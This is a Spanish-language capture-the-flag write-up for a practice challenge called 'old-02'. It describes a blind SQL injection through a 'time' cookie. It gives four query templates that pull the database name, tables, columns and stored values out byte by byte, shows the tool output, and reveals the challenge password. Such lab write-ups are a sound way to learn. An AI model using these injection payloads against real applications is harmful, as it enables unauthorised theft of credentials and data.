# old-02

Necesitamos encontrar la contraseña del administrador. Hay una cookie 'time' que contiene un valor en segundos que se refleja como una fecha en un comentario devuelto por `index.php`. Es vulnerable a SQLi.
<img width="1014" height="497" alt="sql" src="https://github.com/user-attachments/assets/cec2639c-20d7-4cc9-8c83-2b8eadd25384" />

Esto es SQLi a ciegas o 'blind SQL injection'. Usamos los minutos y segundos de la fecha devuelta para obtener byte a byte la estructura de la base de datos por medio de las siguientes consultas:
1. `ORD(SUBSTR(DATABASE(), {i}, 1)` para obtener el nombre de la base de datos actual.
2. `ORD(SUBSTR((SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema = '{db}'), {i}, 1))` para enumerar las tablas de la base de datos.
3. `ORD(SUBSTR((SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema = '{db}' AND table_name = '{t}'), {i}, 1))` para enumerar las columnas de cada tabla.
4. `ORD(SUBSTR((SELECT {c} FROM {db}.{t} LIMIT {row}, 1), {i}, 1))` para revisar el contenido de cada tabla para cada columna.

```
[+] database: chall2
[+] table: admin_area_pw
[+] table: log

[*] Enumerating columns for table: admin_area_pw
[+] column: pw

[*] Enumerating columns for table: log
[+] column: ip
[+] column: time

[*] Dumping values for admin_area_pw.pw
[+] admin_area_pw.pw[0]: kudos_to_beistlab

[*] Dumping values for log.ip

[*] Dumping values for log.time
```

La contraseña es `kudos_to_beistlab`.
